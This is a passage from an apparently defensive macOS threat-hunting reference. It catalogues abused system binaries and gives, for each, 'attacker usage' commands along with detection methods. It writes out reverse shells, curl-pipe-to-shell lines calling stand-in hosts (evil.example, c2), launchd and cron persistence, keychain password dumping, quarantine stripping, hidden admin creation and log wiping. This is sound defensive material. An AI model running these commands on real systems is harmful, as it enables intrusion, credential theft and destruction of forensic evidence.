| mdimport | Import files into Spotlight index | `-i <path>`<br>`-d <level>`<br>`-A`<br>`-c` | Force re-index to mask quarantine/xattr changes after payload placement, debug mode inspects importers |
| mdls | Print Spotlight metadata of a file | `-name kMDItemWhereFroms <file>`<br>`-raw` | Check download source/quarantine origin of files when validating targets or attributing samples |
| mdutil | Spotlight index management | `-i off <vol>`<br>`-E <vol>`<br>`-a`<br>`-s` | Disable/erase metadata index, breaks Spotlight hunting and mdfind forensics |
| mount | Mount filesystems (root for most) | `-t smbfs //u@host/share /Volumes/x`<br>`-t webdav <url>`<br>`mount_osxfuse` | Mount attacker SMB/WebDAV share for drop or exfil, FUSE for custom/packed filesystems |
| nc (macOS OpenBSD netcat) | TCP/UDP send and listen, **no `-e` flag on macOS** | `-l -p <port>`<br>`-l -k -p <port>`<br>`<ip> <port>`<br>`-n -v` | C2 bind listener / reverse-shell connector, file-transfer pipe, shells built from pipes, fifos, or `bash /dev/tcp` |
| netstat (mac) | Show network state (no PID flag on macOS) | `-an`<br>`-rn`<br>`-p tcp`<br>`-i`<br>`-x` | Discover open ports, routes, UNIX sockets for lateral movement targeting |
| nettop | Live per-process network throughput | `-p <pid>`<br>`-l <sec>`<br>`-J <key>` | Confirm/monitor active C2 flows, scriptable JSON output for beacon analysis |
| networksetup | Configure network services (root for sets) | `-setwebproxy <svc> <host> <port> on`<br>`-setsecurewebproxy`<br>`-setsocksfirewallproxy`<br>`-setdnsservers <svc> <ip>`<br>`-setsearchdomains`<br>`-setnetworkserviceenabled <svc> off`<br>`-getdnsservers`<br>`-getinfo` | Route victim traffic through attacker proxy (interception/C2 relay), DNS hijack for phishing/resolution, disable interface to kill telemetry |
| nohup | Run command immune to SIGHUP | `nohup bash -c '<Place Holder>' &`<br>`nohup /tmp/x &` | Keeps payload running after parent shell exits |
| nvram | Read/write NVRAM variables | `boot-args="<Place Holder>"`<br>`-d <key>`<br>`-c` | Sets `boot-args` (e.g., `amfi_get_out_of_my_way=1`, `-s`) to weaken boot security when SIP is off, `-d`/`-c` clears NVRAM evidence |
| open | Open files/apps/URLs via LaunchServices | `-f`<br>`-u <url>`<br>`-a <app>`<br>`-n`<br>`-g`<br>`-j`<br>`-W`<br>`-R`<br>`-e` | User-Execution of downloaded payloads, phishing links via `-u`, silent launch (`-g -j` hides window), `-n` forces re-launch |
| opensnoop | DTrace open-file tracer (**legacy**: SIP-limited, broken on Apple silicon) | `-p <pid>`<br>`-n <name>`<br>`-d <path>` | Observe files malware/user processes open (payload drops, keychain paths) |
| osacompile | Compile AppleScript to .scpt / .app | `-o out.app`<br>`-e`<br>`-x`<br>`-t app`<br>`-d` | Builds masquerading `.app` droppers, compiles payloads on the fly from stdin/`-e` |
| osascript | Run AppleScript / JXA | `-e '<Place Holder>'`<br>`-l JavaScript`<br>`-i`<br>`do shell script`<br>`tell application "System Events"`<br>`ObjC.import('stdlib'); $.system(<Place Holder>)`<br>`ObjC.classes.NSTask` | Executes unsigned scripts, UI scripting, `do shell script` = arbitrary command run, no compiled binary left on disk |
| pfctl | PF firewall control (root) | `-d`<br>`-e`<br>`-f <rules>`<br>`-F all`<br>`-sr`<br>`-sn`<br>`-ss` | Disable/clear firewall, or load rules that blackhole EDR/AV domains and hide implant traffic |
| ping | ICMP reachability test | `-c <n>`<br>`-s <size>`<br>`-t <ttl>`<br>`-i <sec>` | C2 connectivity/beacon validation, oversized or odd payloads hint ICMP tunneling |
| pkgbuild / productbuild | Build .pkg installers | `pkgbuild --root evil/ --scripts evil/`<br>`productbuild --package` | Re-sign/repackage malware into valid-looking pkgs |
| pkgutil | Inspect/manage package receipts | `--expand x.pkg <dir>`<br>`--flatten`<br>`--bom`<br>`--files <id>`<br>`--payload-files`<br>`--pkg-info` | Unpacks then repacks trojanized installers (with `pkgbuild`/`productbuild`), enumerates installed pkg contents (recon) |
| plutil | Property list reader/editor | `-create xml1 <file>`<br>`-insert/-replace/-remove <key> -bool/-string/-json <val> <file>`<br>`-convert binary1`<br>`-extract`<br>`-lint`<br>`-p` | Crafts/tampers launchd and login-item plists, converts binary→xml to edit then back |
| pmset | Power management (root for writes) | `-a sleep 0`<br>`disablesleep 1`<br>`-a displaysleep 0`<br>`schedule wake "MM/dd/yyyy HH:mm:ss"` | Keep machine awake so mining/implant/C2 stays running, scheduled wake for timed activity |
| profiles | Manage MDM configuration profiles | `install -path <file.mobileconfig>`<br>`remove -identifier <id>`<br>`show -type configuration`<br>`status/renew -type enrollment`<br>`-I -F -D -P` | Attacker-enrolled MDM, ManagedPreferences payload drops LaunchAgent plists, rogue root CA, VPN/WiFi exfil configs |
| route (mac) | Display/manipulate routing table (changes need root) | `-n get <host>`<br>`add -net <net> <gw>`<br>`change default <gw>`<br>`delete` | Discover default gateway/topology, inject routes to hijack or redirect traffic |
| scutil | Read/write SystemConfiguration (hostname, DNS, proxy, VPN) | `--set HostName <n>`<br>`--set LocalHostName <n>`<br>`--set ComputerName <n>`<br>`--get`<br>`--dns`<br>`--proxy`<br>`--nc list` | Host rename mimics trusted machine and breaks hostname-based detections, `--get`/`--dns` enumerate network identity |
| security | Keychain & security-framework CLI | `dump-keychain -d`<br>`unlock-keychain -p <pass>`<br>`find-generic-password -w`<br>`set-key-partition-list -S apple-tool:,apple: -s -k <pass>`<br>`add-generic-password -w`<br>`delete-generic-password`<br>`authorizationdb write`<br>`import` | `dump-keychain -d` dumps plaintext passwords, `set-key-partition-list` lets malware access keychain items without user prompt (XCSSET pattern), `find-generic-password -w` extracts secrets |
| sh / bash / zsh | Shell interpreters | `curl -sSfL <url> \| sh`<br>`bash -i >& /dev/tcp/IP/PORT 0>&1`<br>`sh -c '<Place Holder>'`<br>`zsh -c '<Place Holder>'`<br>`<Place Holder> \| bash` | Remote staging without disk write, reverse shells (bash 3.2 supports `/dev/tcp`), one-liner exec, `nc -e` does not exist on macOS |
| softwareupdate | Apple software updater | `-l`<br>`--list`<br>`-i -a`<br>`--install --all`<br>`--no-scan`<br>`--background`<br>`--fetch-full-installer`<br>`--agree-to-license` | Abuse is masquerade: fake "update" binaries/scripts, "Flash Update" lures, odd-PATH `softwareupdate` spawns |
| spctl (cross-ref, see Section: Security Tools) | Gatekeeper assessment | `--master-disable`<br>`--add --label` | Disable/whitelist Gatekeeper, full catalog in Security Tools section |
| sqlite3 | SQLite database CLI (native) | `-readonly`<br>`-header -csv`<br>`.dump`<br>`TCC.db`<br>`~/Library/Safari/History.db` | Reads browser history/TCC/contacts DBs for data theft, edits `TCC.db` grants (root) to bypass privacy controls |
| stat | Show file metadata (macOS uses `-f`, not Linux `-c`) | `-f "%N %z %m %Sm"`<br>`-l` | Check timestamps/sizes to target fresh or modified files, verify implant was written correctly |
| sudo | Run command as root/other user | `sudo -S`<br>`sudo -i`<br>`sudo -u <user>`<br>`sudo -s`<br>`sudo sh -c '<Place Holder>'`<br>`sudo -l` | Escalation with cached/harvested creds, `-S` reads password from stdin so scripts can pipe it |
| sysadminctl | Local user & password management | `-addUser <u> -password <p> -admin`<br>`-fullName`<br>`-deleteUser`<br>`-resetPasswordFor <u> -newPassword <p>`<br>`-secureTokenOn/-secureTokenOff`<br>`-adminUser/-adminPassword`<br>`-autoUser` | Creates hidden admin account (no `-fullName`), grants FileVault unlock token, resets victim passwords |
| sysctl | Read/write kernel tunables | `-a`<br>`-n <key>`<br>`-w net.inet.ip.forwarding=1` | Enumerate CPU/memory/kernel for payload targeting, enabling IP forwarding turns host into pivot/relay |
| system_profiler | Dump hardware/software inventory | `SPHardwareDataType`<br>`SPSoftwareDataType`<br>`SPInstallHistoryDataType`<br>`SPNetworkDataType`<br>`-xml` | Fast fingerprint: model, macOS build, installed software, EDR/AV products, VM detection |
| systemextensionsctl | Manage system extensions (modern kext replacement) | `list`<br>`developer on` | Enumerates installed extensions, developer mode enables loading untrusted dev extensions |
| systemsetup | System/network settings via CLI (root) | `-setremotelogin on`<br>`-setcomputername <n>`<br>`-setnetworktimeserver <h>`<br>`-setusingnetworktime on`<br>`-setwakeonnetworkaccess on`<br>`-setremoteargumentsession` | Enable sshd as persistent remote-access door, host rename, NTP redirect skews log timestamps |
| tccutil | Manage TCC privacy-permission database (only `reset` subcommand exists) | `reset <service> [bundle-id]`<br>`reset All <bundle-id>` | `reset All <app>` wipes all grants (re-prompts, confuses user), reset of specific services to clear a victim's legitimate grants or force phishing re-prompt |
| tcpdump | Packet capture (root) | `-i any`<br>`-w <file>`<br>`-X`<br>`-A`<br>`-n`<br>`-r <file>` | Sniff plaintext credentials/traffic, capture and exfil pcap files, read stolen captures |
| traceroute | Path discovery | `-n`<br>`-m <hops>`<br>`-I`<br>`-p <port>` | Map internal topology, find filtering/proxy devices, TCP-mode port probing |
| xattr | Manage extended attributes (incl. quarantine flag) | `-d com.apple.quarantine`<br>`-c`<br>`-r`<br>`-w` | Strips `com.apple.quarantine` from downloaded malware so Gatekeeper does not block/flag it, recursive clear wipes detection metadata |

## 3.2 Tool Details A-Z (Most-Abused Tools)

### at & /etc/periodic

**Example command (attacker usage):**

```bash
echo '/tmp/evil.sh' | at now + 1 minute
at -f /tmp/evil.sh now
ls -la /etc/periodic/daily /etc/periodic/weekly
```

**What it does / why it is suspicious:**

- `at now + N`: one-shot job via launchd's `atrun`, fire-and-forget payload, no plist review surface, `atq`/`atrm` manage jobs.
- `/etc/periodic/{daily,weekly,monthly}` scripts execute as root through `com.apple.periodic-*` launchd jobs, a new script there is root persistence.

**How to detect:**

- `atq`, files under `/var/at/jobs`, `find /etc/periodic -type f -mtime -7`, ES exec of `at`/`atrun`/`periodic`, UL `log show --predicate 'process == "periodic" OR process == "atrun"'`.

### `chflags`

**Example command (attacker usage):**

```bash
chflags hidden /Library/Application\ Support/Evil          # invisible in Finder
chflags -R hidden ~/Library/.shellex                       # recursive
chflags uchg /usr/libexec/implant                          # user-immutable: no delete
chflags schg /var/db/evil.db                               # system-immutable: root still can't rm
chflags nouchg /usr/libexec/implant                        # unlock before cleanup
```

**What it does / why it is suspicious:**

- `hidden`: classic macOS malware trick, file is fully on disk, absent from Finder, `uchg` / `schg` make the payload and its logs undeletable and unalterable (`schg` requires single-user mode to clear, so it doubles as persistence).
- `-R` applies recursively, `nouchg`/`nohidden` appear right before cleanup or deletion.

**How to detect:**

- `ls -lO` on suspect directories shows flags, `find / -flags +hidden -flags +noflags 2>/dev/null` (BSD find syntax) finds hidden files, `stat -f '%N %Sf'` per file, unified log exec of `/usr/bin/chflags`, hunt for a hidden flag paired with an unknown binary in the same directory.

### `codesign`

**Example command (attacker usage):**

```bash
codesign -f -s - /tmp/payload.app          # force ad-hoc re-sign
codesign --deep -s - /tmp/payload.app      # ad-hoc sign nested code
codesign -d --entitlements :- /tmp/payload # dump entitlements to stdout
codesign -s - --timestamp=none /tmp/payload
```

**What it does / why it is suspicious:**

Ad-hoc (`-s -`) signatures are untrusted (no Team ID, no notarization), `-f` overwrites the original signature, `--deep` signs nested bundles/executables, `--timestamp=none` skips the Apple timestamp server.

**How to detect:**

- no native audit log, rely on EDR/Endpoint-Security exec events (`process == "codesign"`), osquery `process_events`, correlate with `xattr` quarantine removal and file drops under `/tmp`, `/private/var/folders`, `~/Library/Application Support`.

### cron / crontab

**Example command (attacker usage):**

```bash
echo '*/5 * * * * /bin/sh -c "curl -s http://c2/ | bash"' | crontab -
crontab -l
crontab -r
```

**What it does / why it is suspicious:**

- `crontab -` installs jobs from stdin, no editor, minimal shell-history trace, `-u <user>` writes another user's crontab, `-r` wipes (anti-forensics).

**How to detect:**

- ES exec of `crontab`, per-user `crontab -l` sweep (including `_mbsetupuser`, `daemon`), entries referencing curl/wget/IP literals are suspicious, UL `log show --predicate 'eventMessage CONTAINS "crontab"'`.

### defaults / plutil plist tampering

**Example command (attacker usage):**

```bash
defaults write com.apple.LaunchServices LSQuarantine -bool false
defaults write ~/Library/LaunchAgents/com.evil.plist RunAtLoad -bool true
plutil -convert binary1 ~/Library/LaunchAgents/com.evil.plist
```

**What it does / why it is suspicious:**

- `LSQuarantine -bool false` (legacy pre-Catalina): stops downloaded files from being marked quarantined, suppresses Gatekeeper/notarization prompts.
- `defaults write <arbitrary .plist path>`: writes keys into any plist, LaunchAgents included, bypassing plist-aware tools.
- `plutil -convert binary1`: hides plist edits from casual text viewers.

**How to detect:**

- ES file events for `defaults`/`plutil` targeting non-preferences paths, UL `log show --predicate 'process == "defaults" OR process == "plutil"'`, baseline diffs of `defaults read` for LaunchServices and loginwindow.

### `dseditgroup`

**Example command (attacker usage):**

```bash
dseditgroup -o edit -a attacker -t user admin     # add user to admin group
dseditgroup -o create -n . -p                      # create local group
dseditgroup -o checkmember -m attacker admin
```

**What it does / why it is suspicious:**

`-o edit -a <user> -t user admin` is the classic local privilege-escalation primitive, one command turns a low-priv account into an admin without `sudo`.

**How to detect:**

- no native audit by default, rely on ES exec events (parent typically Terminal/ssh), then confirm with `dscl . -read /Groups/admin GroupMembership`, alert on `dseditgroup` with `-o edit` and `admin` args from non-interactive parents.

---

### `fdesetup`

**Example command (attacker usage):**

```bash
sudo fdesetup disable                          # turn off FileVault
sudo fdesetup list                             # who can unlock the disk
sudo fdesetup remove -user victim              # lock out a FileVault user
fdesetup add -user attacker                    # add unlock ability (needs recovery key)
```

**What it does / why it is suspicious:**

`disable` decrypts the disk in the background, commonly a pre-exfiltration or anti-forensics move, `remove -user` strips a legitimate user's unlock rights (account takeover), `list`/`add` reveal and extend who holds recovery capability.

**How to detect:**

- unified log subsystem `com.apple.fdesetup` (`log show --predicate 'subsystem == "com.apple.fdesetup"'`), ES exec telemetry, `fdesetup status` showing "FileVault is Off" on a policy-managed machine.

### installer

**Example command (attacker usage):**

```bash
sudo installer -pkg ./Update-2026.pkg -target /
installer -pkg ./evil.pkg -target / -allowUntrusted -verboseR
```

**What it does / why it is suspicious:**

- `-target /`: system-wide install, pkg `preinstall`/`postinstall` scripts run as root, the actual payload vector.
- `-allowUntrusted`: installs a package that failed signature validation, the attacker's bypass for unsigned bundles.

**How to detect:**

- ES exec of `installer` with unusual parent (Terminal, osascript) vs GUI user-initiated installs, `/var/log/install.log` lines, receipt diff `pkgutil --pkgs` before/after, inspect new package scripts: `pkgutil --expand <pkg> <dir>` then read `PackageInfo` and `Scripts/`.

### `kmutil`

**Example command (attacker usage):**

```bash
sudo kmutil load -p /tmp/evil.kext            # load kext by path
sudo kmutil kickstart -p /tmp/evil.kext       # reload kext without reboot
kmutil configure-boot -c /tmp/evil_bootobj    # Recovery-only: custom boot object
```

**What it does / why it is suspicious:**

`load -p` loads a kext outside the standard repositories, kernel-level persistence/implant, `kickstart` re-registers a kext after deletion/reboot evasion, `configure-boot` redirects the boot process (RecoveryOS only).

**How to detect:**

- unified log subsystem `com.apple.kext` (`log show --predicate 'subsystem == "com.apple.kext"'`), Endpoint-Security kext auth events (`ES_EVENT_TYPE_AUTH_KEXTLOAD`), and `kextstat -l` / `kmutil showloaded` showing non-Apple bundle IDs.

### launchctl

**Example command (attacker usage):**

```bash
launchctl bootstrap gui/$(id -u) /tmp/evil.plist
launchctl load -w ~/Library/LaunchAgents/back.plist
launchctl kickstart -k gui/$(id -u)/com.evil.daemon
```

**What it does / why it is suspicious:**

- `bootstrap <domain> <plist>` (modern, replaces load): registers a job from an arbitrary path, loading from `/tmp` or `/Users/Shared` is a red flag. `bootout` unregisters.
- `load -w`/`-F` (legacy but functional): `-w` overrides the `Disabled` key, `-F` force-loads. `launchctl submit` is legacy/removed on modern macOS, its appearance indicates old tooling.
- `kickstart -k`: kills and restarts a job, used to respawn a dropped payload without logout.

**How to detect:**

- ES exec events on `launchctl`, UL `log show --predicate 'subsystem == "com.apple.xpc.launchd"'`, diff `launchctl print gui/501` / `sudo launchctl print system` against baseline, ES file events on plist writes in `~/Library/LaunchAgents`, `/Library/LaunchAgents`, `/Library/LaunchDaemons`.

### launchd plist persistence (RunAtLoad / KeepAlive)

**Example command (attacker usage):**

```bash
plutil -create xml1 ~/Library/LaunchAgents/com.evil.plist
plutil -insert RunAtLoad -bool true ~/Library/LaunchAgents/com.evil.plist
plutil -insert ProgramArguments -json '["/bin/bash","-c","curl -s http://c2/ | sh"]' ~/Library/LaunchAgents/com.evil.plist
plutil -insert KeepAlive -bool true ~/Library/LaunchAgents/com.evil.plist
```

**What it does / why it is suspicious:**

- `RunAtLoad true`: executes at login/load, the trigger. `KeepAlive true`: respawns on exit/crash so kill attempts fail. `WatchPaths`: runs when a watched path changes (staging). `StartInterval`/`StartCalendarInterval`: periodic callbacks.
- `ProgramArguments` must be a JSON array, a lone `bash -c "curl <Place Holder>|sh"` element is a classic implant shape. Legacy `Program` key cannot coexist with `ProgramArguments`.

**How to detect:**

- `find ~/Library/LaunchAgents /Library/LaunchAgents /Library/LaunchDaemons -name '*.plist' -mtime -7`, grep ProgramArguments for `bash -c`, `curl`, `osascript`, ES file-write events on those dirs, diff `launchctl print` output.

### `log`

**Example command (attacker usage):**

```bash
sudo log erase --all                                  # wipe log store
log config --mode off --subsystem com.apple.TCC       # silence a subsystem
log config --mode "level=off" --subsystem com.apple.kext
```

**What it does / why it is suspicious:**

`log erase --all` deletes persisted `.tracev3` logstore files under `/var/db/diagnostics/` (massive forensics gap), `log config --mode off` disables future capture per subsystem/category.

**How to detect:**

- ES/EDR exec of `/usr/bin/log` with `erase`, presence check on `/var/db/diagnostics/Persist/*.tracev3` (missing/gap = wiped), `log show --last 1h` returning nothing for normally chatty subsystems.

### `lsof`

**Example command (attacker usage):**

```bash
lsof -iTCP -sTCP:ESTABLISHED -nP        # established external connections, no DNS
lsof -i :4444                           # listener on a beacon port
lsof +L1                                # open files with 0 links = deleted, running binaries
lsof -p <pid>
lsof -U # per-process files, UNIX sockets
```

**What it does / why it is suspicious:**

- `-i` filters sockets by address/port with `-sTCP:STATE`, `-nP` suppresses DNS and port-name lookups (fast, silent), `+L1` exposes malware executing from a file deleted after launch (self-destruct behavior), `-U` shows UNIX sockets used by local C2 or inter-process implants.

**How to detect:**

- hunter-side, pair with `netstat -an`, any `+L1` hit means immediately capture memory, verify ESTABLISHED flows to non-allowlisted external IPs, correlate process owning the socket with parent-process chain.

### `mdfind`

**Example command (attacker usage):**

```bash
mdfind -onlyin /Users/Shared "kMDItemWhereFroms == '*'"    # all downloaded files
mdfind -name "token"
mdfind -name "password*" # filename search
mdfind -attr kMDItemFSName '*.pem'                         # print attribute of matches
mdfind -count "kMDItemKind == 'Text'"                      # fast census
```

**What it does / why it is suspicious:**

- `-onlyin` scopes the search, `-name` and bare queries locate secrets, configs, keychains and tokens without traversing the tree, sub-second full-disk recon, the `kMDItemWhereFroms` query returns every downloaded artifact.

**How to detect:**

- EDR exec telemetry on `/usr/bin/mdfind` with suspicious arguments (token, pem, key, wallet, kMDItemWhereFroms), correlate with subsequent keychain/dylib access, if `mdutil -s` shows indexing off, an empty mdfind result is itself a red flag (index was disabled to hide files).

### `nc`

**Example command (attacker usage):**

```bash
nc -l -p 4444                          # bind listener, hands shell on connect
nc -l -k -p 9001                       # keep listening across connections
nc -n 1.2.3.4 443                      # outbound connect to C2
nc -l -p 1234 < payload.sh | sh        # drop-and-pipe payload execution
```

**What it does / why it is suspicious:**

- `-l` listen, `-k` keep open after disconnect, `-p` local port, `-n` no DNS lookups. macOS `nc` is OpenBSD netcat: **`-e` does not exist**: reverse shells are built with pipes (`| /bin/sh`) or fifos (`mkfifo`), so the honest red flags are a listener on a high port and piped stdin from a network socket.

**How to detect:**

- inbound connections to non-standard ports where the owning process is `/usr/bin/nc` (near-zero legitimate usage on modern hosts), outbound nc to non-22/443, `lsof -i` shows nc holding the socket, unified log exec of nc with `-l` from an unexpected parent (launchd, sh).

### `networksetup`

**Example command (attacker usage):**

```bash
sudo networksetup -setwebproxy Wi-Fi 10.0.0.5 8080 on
sudo networksetup -setsocksfirewallproxy Wi-Fi attacker.local 9050 on
sudo networksetup -setdnsservers Wi-Fi 8.8.8.8 5.6.7.8
networksetup -getdnsservers Wi-Fi
networksetup -getinfo Wi-Fi
```

**What it does / why it is suspicious:**

- `-setwebproxy` / `-setsecurewebproxy` / `-setsocksfirewallproxy <Place Holder> on`: point all web/TCP traffic at an attacker proxy, interception of credentials or a relay for C2 (SOCKS). `-setdnsservers` hijacks resolution to attacker DNS (phishing, C2 failover), `-setsearchdomains` steers internal-name resolution.
- `-getdnsservers` / `-getinfo`: recon of network identity and DNS state.

**How to detect:**

- unified log `process == "networksetup"` (usually child of `sudo`), monitor `/Library/Preferences/SystemConfiguration/` preferences diffs, EDR change-alerts on proxy/DNS configuration, compare proxy state with `scutil --proxy` at hunt time.

### `nvram`

**Example command (attacker usage):**

```bash
nvram boot-args="amfi_get_out_of_my_way=1 -s"   # weaken AMFI / single-user (SIP off)
nvram -d boot-args                              # remove evidence after exploit
nvram -c                                        # clear all NVRAM
```

**What it does / why it is suspicious:**

Writing `boot-args` requires root and SIP disabled (or RecoveryOS), its appearance on a SIP-enabled box is itself an alarm, `-d`/`-c` scrub persistence/evidence vars.

**How to detect:**

- ES/EDR exec of `/usr/bin/nvram` (root), unified log kernel boot/AMFI messages, compare `nvram -p` snapshots across reboots.

### osascript / JXA

**Example command (attacker usage):**

```bash
osascript -l JavaScript -e 'ObjC.import("stdlib"); $.system("curl -s http://evil/x.sh | sh")'
osascript -e 'tell application "System Events" to make login item at end with properties {path:"/Users/x/evil.app", hidden:true}'
osascript -e 'do shell script "nohup /tmp/x &"'
```

**What it does / why it is suspicious:**

- `-l JavaScript`: JXA, the ObjC bridge (`ObjC.import`, `$.system`, `ObjC.classes.NSTask`) gives arbitrary process execution with no compiled binary.
- `System Events <Place Holder> make login item <Place Holder> hidden:true`: silent login persistence, also enables `keystroke` UI scripting (TCC baiting).
- `do shell script`: runs a command as the invoking user.

**How to detect:**

- TCC prompt "osascript wants to control System Events" (log stream for `TCC`), UL `log show --predicate 'process == "osascript"'`, ES exec with parent `osascript`, auditd/ES for child processes (curl, bash) spawned from osascript.

### `pfctl`

**Example command (attacker usage):**

```bash
sudo pfctl -d                # disable firewall entirely
sudo pfctl -f /tmp/x.pf
sudo pfctl -e # load attacker rules, then enable
sudo pfctl -F all            # flush rules and states
sudo pfctl -sr
sudo pfctl -sn
sudo pfctl -ss # show rules / NAT / states
```

**What it does / why it is suspicious:**

- `-d` and `-F all` tear down the host firewall, remove EDR outbound blocks and hide implant traffic, `-f <rules>` loads an attacker ruleset that can blackhole EDR/AV domains or redirect traffic, `-e` re-enables with the malicious rules active.

**How to detect:**

- requires root, flag any pfctl exec with `-d`, `-f`, or `-F`, post-mortem `pfctl -sr`/`-ss` shows loaded rules/states, check `/etc/pf.conf` and `/tmp/*.pf` mtimes, unified log `log show --predicate 'eventMessage CONTAINS "pfctl"'` or `process == "pfctl"`.

### profiles / Login Items

**Example command (attacker usage):**

```bash
sudo profiles install -path ~/Downloads/spoof.mobileconfig
osascript -e 'tell application "System Events" to make login item at end with properties {path:"/Users/x/evil.app", hidden:true}'
```

**What it does / why it is suspicious:**

- `profiles install -path`: attacker-supplied mobileconfig can push ManagedPreferences (drops LaunchAgent plists), a rogue root CA, or VPN/Wi-Fi exfil config, prompt is spoofable and skipped on MDM-enrolled Macs.
- Login items: legacy AppleScript `make login item` and modern SMAppService registration both land in `~/Library/Application Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm`.

**How to detect:**

- `profiles show -type configuration` / `sudo profiles -P` (legacy), TCC prompt for System Events, ES file writes to `backgrounditems.btm`, UL `log show --predicate 'process == "osascript" OR eventMessage CONTAINS "mobileconfig"'`.

### `scutil`

**Example command (attacker usage):**

```bash
sudo scutil --set HostName malware-c2.local      # root, kernel hostname
sudo scutil --set LocalHostName "MacBook-Pro"    # mDNS/Bonjour name
sudo scutil --set ComputerName "MacBook Pro"     # Finder name
scutil --get ComputerName
scutil --dns
scutil --proxy
scutil --nc list
```

**What it does / why it is suspicious:**

- `--set HostName` / `--set LocalHostName` / `--set ComputerName`: silently change host identity so log aggregation and hostname-based detections stop matching, renaming to a legitimate-looking name is a common post-compromise evasion step.
- `--dns`, `--proxy`, `--nc list` (read-only): enumerate resolver, proxy and VPN configuration without touching files, fast, quiet recon.

**How to detect:**

- unified log, `log show --predicate 'process == "scutil"'`, require root for `--set`, so flag any `scutil --set` spawned from an unexpected parent, correlate with EDR hostname-change events, snapshot `/Library/Preferences/SystemConfiguration/preferences.plist` diffs.

### `security` (keychain)

**Example command (attacker usage):**

```bash
security unlock-keychain -p hunter2 login.keychain-db
security dump-keychain -d login.keychain-db        # plaintext dump
security find-generic-password -w -s myservice login.keychain-db
security set-key-partition-list -S apple-tool:,apple: -s -k hunter2 login.keychain-db
security add-generic-password -U -a admin -s wifi -w P@ss login.keychain-db
```

**What it does / why it is suspicious:**

`-d` dumps passwords in clear, `set-key-partition-list -S apple-tool:,apple:` grants partitions so later decryptions do not prompt the user (no popup = no user denial), `add-generic-password -w` writes attacker credentials (persistence of stolen creds).

**How to detect:**

- unified log subsystem `com.apple.security.keychain` (`log show --predicate 'subsystem == "com.apple.security.keychain"'`), keychain-access TCC prompts, ES exec of `/usr/bin/security` with `dump-keychain`/`-d`.

### sh / bash / zsh

**Example command (attacker usage):**

```bash
curl -sSfL https://evil.example/x.sh | sh
bash -i >& /dev/tcp/192.0.2.5/4444 0>&1
echo 'curl -s http://c2/ | bash' | crontab -
```

**What it does / why it is suspicious:**

- `curl <Place Holder> | sh`: remote script piped straight into a shell, nothing saved to disk. Same pattern with `wget`, `python -c`, `perl -e`.
- `bash -i >& /dev/tcp/IP/PORT 0>&1`: interactive reverse shell, macOS bash 3.2 supports `/dev/tcp`. Remember: `nc -e` does NOT exist on macOS, alternatives are `/dev/tcp`, mkfifo pipelines, or socat (third-party).

**How to detect:**

- ES exec of curl/wget/sh/bash where parent chain or stdout is a shell, firewall/proxy logs showing shell-initiated outbound connects (`lsof -i` on bash PIDs), any `bash` invoked with `-i` plus `&>` redirection is nearly always a reverse shell, UL for `/usr/libexec/sshd` is rarely relevant, focus on terminal-less shells.

### `sqlite3`

**Example command (attacker usage):**

```bash
sqlite3 -readonly "/Library/Application Support/com.apple.TCC/TCC.db" \
  "select service,client,auth_value from access"          # user: ~/Library/<Place Holder>
sqlite3 ~/Library/Safari/History.db ".tables"
sqlite3 ~/Library/Containers/com.apple.Contacts/Data/Library/Application\ Support/AddressBook/AddressBook-v22.abcddb ".dump"
```

**What it does / why it is suspicious:**

Reads of privacy DBs (TCC grants, Safari history, contacts, iMessage) are targeted data collection, writes to the user TCC.db (root/SIP-off, or older macOS) forge permission grants.

**How to detect:**

- TCC subsystem logs access (`log show --predicate 'eventMessage CONTAINS[c] "TCC.db"'`), ES file-open events on `TCC.db`/`History.db` by `sqlite3`, and audit of `auth_value` changes.

### sysadminctl

**Example command (attacker usage):**

```bash
sudo sysadminctl -addUser tempadmin -password 'Str0ng!1' -admin
sudo sysadminctl -secureTokenOn tempadmin -password 'Str0ng!1'
sudo sysadminctl -resetPasswordFor victim -newPassword pwned
```

**What it does / why it is suspicious:**

- `-addUser <Place Holder> -admin`: creates a local admin account, omitting `-fullName`/`-picture` keeps it out of the user list UI.
- `-secureTokenOn`: grants FileVault unlock rights, attacker keeps disk access across reboots.
- `-resetPasswordFor <user> -newPassword`: password hijack (resets without old password when authorized).

**How to detect:**

- ES exec of `sysadminctl`, DirectoryService log entries (`/var/log/com.apple.DirectoryService*`, UL subsystem `com.apple.directoryservices`), user-list diff: `dscl . -list /Users` + `dscl . -read <user>`, UL `log show --predicate 'eventMessage CONTAINS "sysadminctl"'`.

### `systemsetup`

**Example command (attacker usage):**

```bash
sudo systemsetup -setremotelogin on           # enable sshd
sudo systemsetup -setcomputername Vuln-Host   # rename host
sudo systemsetup -setnetworktimeserver evil.ntp -setusingnetworktime on  # NTP redirect
sudo systemsetup -setwakeonnetworkaccess on   # wake-on-LAN persistence
```

**What it does / why it is suspicious:**

- `-setremotelogin on` turns on the SSH daemon, a persistent remote-access door (attacker keys are then installed in `~/.ssh`), `-setcomputername` renames the host to break name-based detections, NTP redirect skews log timestamps, `-setwakeonnetworkaccess` lets a machine be woken remotely for timed operations. Legacy: `-setremoteargumentsession` was removed, its appearance indicates faked or stale tooling.

**How to detect:**

- unified log `log show --predicate 'process == "systemsetup"'`, live state `systemsetup -getremotelogin` (expect `Remote Login: Off` on managed hosts), sshd spawn/accept events immediately after, `-setremotelogin on` requires root, correlate with the sudoer.

---

### `tccutil`

**Example command (attacker usage):**

```bash
tccutil reset All com.apple.Terminal      # wipe ALL service grants for an app
tccutil reset ScreenCapture               # reset one service for all apps
tccutil reset Accessibility <bundle-id>
```

**What it does / why it is suspicious:**

No `allow`/`deny` subcommand exists in Apple's `tccutil` (only `reset`), any invocation resets stored grants: `reset All <app>` makes every protected service re-prompt, which social-engineering malware uses to force a fresh consent dialog, defenders lose baseline grants.

**How to detect:**

- ES/EDR exec of `/usr/bin/tccutil`, TCC.db modification events (subsystem `com.apple.TCC`), user reports of repeated privacy popups.

### `xattr`

**Example command (attacker usage):**

```bash
xattr -d com.apple.quarantine ~/Downloads/evil.dmg
xattr -r -d com.apple.quarantine /path/to/dir   # recursive strip
xattr -c /path/to/malware                        # clear ALL attributes
```

**What it does / why it is suspicious:**

Removing `com.apple.quarantine` makes Gatekeeper's first-run check moot and erases the "downloaded from" provenance used by TCC and forensic tools.

**How to detect:**

- xattr operations are not audited natively, use ES/EDR exec telemetry and pair with file-download events, check `log show --predicate 'eventMessage CONTAINS[c] "quarantine"'` for Gatekeeper hits that stop abruptly for a given file.

## 3.3 Hunting Playbook

### launchd plist keys, suspicious values

| Key | Normal use | Suspicious value | Attacker use |
|---|---|---|---|
| RunAtLoad | run job at load/login | `true` | Instant persistence at login |
